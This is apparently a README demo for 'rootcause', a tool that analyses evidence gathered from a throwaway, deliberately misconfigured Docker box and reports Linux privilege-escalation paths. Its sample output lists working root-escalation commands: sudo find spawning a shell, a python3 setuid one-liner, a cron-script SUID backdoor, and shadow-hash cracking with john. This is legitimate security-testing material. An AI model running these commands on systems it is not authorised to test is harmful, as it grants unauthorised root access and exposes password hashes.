# End-to-end demo

`vulnbox.sh` builds a throwaway Linux box in Docker with several classic
privilege-escalation misconfigs, runs the real `collect.sh` on it as an
unprivileged user, and analyzes the result with rootcause. The box is a
container that is deleted when the run finishes, so nothing touches your host.

```sh
make demo-box        # or: sh demo/vulnbox.sh
```

Needs Docker. rootcause never runs inside the container; it only reads the text
`collect.sh` produced, exactly as it would with output you pasted from a target.

The box is set up with:

1. `bob ALL=(root) NOPASSWD: /usr/bin/find` — sudo a GTFOBins binary.
2. a copy of `python3` with the `cap_setuid` capability.
3. a root cron job that runs a world-writable `/opt/backup.sh`.
4. `bob` in the `shadow` group, so `/etc/shadow` is readable.

rootcause reads the collected evidence and prints:

```
rootcause: 5 findings   (1 critical  4 high)

1. [CRITICAL] sudo find -> root shell (GTFOBins)  (firm)
   You may run /usr/bin/find via sudo; find can spawn a root shell.
   ! The sudo rule shown is `/usr/bin/find` — keep its path/args.
      $ sudo /usr/bin/find . -exec /bin/sh \; -quit
   see https://gtfobins.github.io/gtfobins/find/

2. [HIGH] cap_setuid on python3 -> root shell  (firm)
   /opt/python3 carries cap_setuid, so it can set uid 0 and drop you into a root shell.
      $ /opt/python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'
   see https://gtfobins.github.io/gtfobins/python3/

3. [HIGH] root cron runs writable script /opt/backup.sh  (firm)
   A root cron job executes /opt/backup.sh, which you can modify; it runs as root on the next tick.
      $ echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' >> /opt/backup.sh
      $ # wait for the cron tick, then:
      $ /tmp/rootbash -p

4. [HIGH] You are in the shadow group -> read /etc/shadow  (firm)
   The shadow group can read /etc/shadow; crack root's hash offline, then su.
      $ unshadow /etc/passwd /etc/shadow > /tmp/h
      $ john --wordlist=/usr/share/wordlists/rockyou.txt /tmp/h
      $ su root

5. [HIGH] /etc/shadow is readable -> crack the root hash  (firm)
   You can read /etc/shadow; crack root's hash offline, then su.
      $ unshadow /etc/passwd /etc/shadow > /tmp/h   # or copy both to your box
      $ john --wordlist=/usr/share/wordlists/rockyou.txt /tmp/h
      $ su root
```

Every path here is real: `collect.sh` gathered it from the live container, and
each command works against that box.
